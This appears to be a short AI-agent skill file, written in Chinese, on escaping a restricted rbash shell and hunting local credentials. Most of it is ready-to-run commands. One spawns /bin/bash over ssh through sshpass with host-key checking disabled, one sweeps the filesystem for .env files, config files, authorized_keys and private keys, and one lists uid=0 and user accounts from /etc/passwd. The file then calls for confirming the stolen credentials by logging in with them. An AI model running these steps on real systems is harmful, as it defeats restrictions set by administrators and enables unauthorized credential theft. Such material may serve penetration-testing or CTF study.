---
name: rbash-escape
description: "受限 rbash 逃逸与本地凭据排查"
---

# 受限 Shell 逃逸与本地凭据猎杀

- **用 sshd 直拉绕过登录 Shell 限制**：`rbash` 只限制登录会话内建与 `PATH`，`sshpass ... ssh -t "/bin/bash"` 或 `scp` 常可直接逃逸或取回受限文件。
- **私钥/账号表闭环核验**：用 `ssh-keygen -y` 导出公钥、`diff` 备份私钥副本；用 `awk` 查 `/etc/passwd` 非 root 的 `uid=0` 或带空格用户名陷阱。

```bash
sshpass -p '<PASS>' ssh -o StrictHostKeyChecking=no -p <PORT> <USER>@<HOST> -t "/bin/bash"
find / -xdev \( -name '.env' -o -name '*.conf' -o -name 'authorized_keys' -o -name 'id_*' \) 2>/dev/null | head -40
awk -F: '$3==0 || $3>=1000 {printf "[%s] uid=%s home=%s\n",$1,$3,$6}' /etc/passwd
```
- **判据**：进入后 `cd /`、`echo $0` 不再报 `restricted`，且提取凭据经实际认证复验可用。

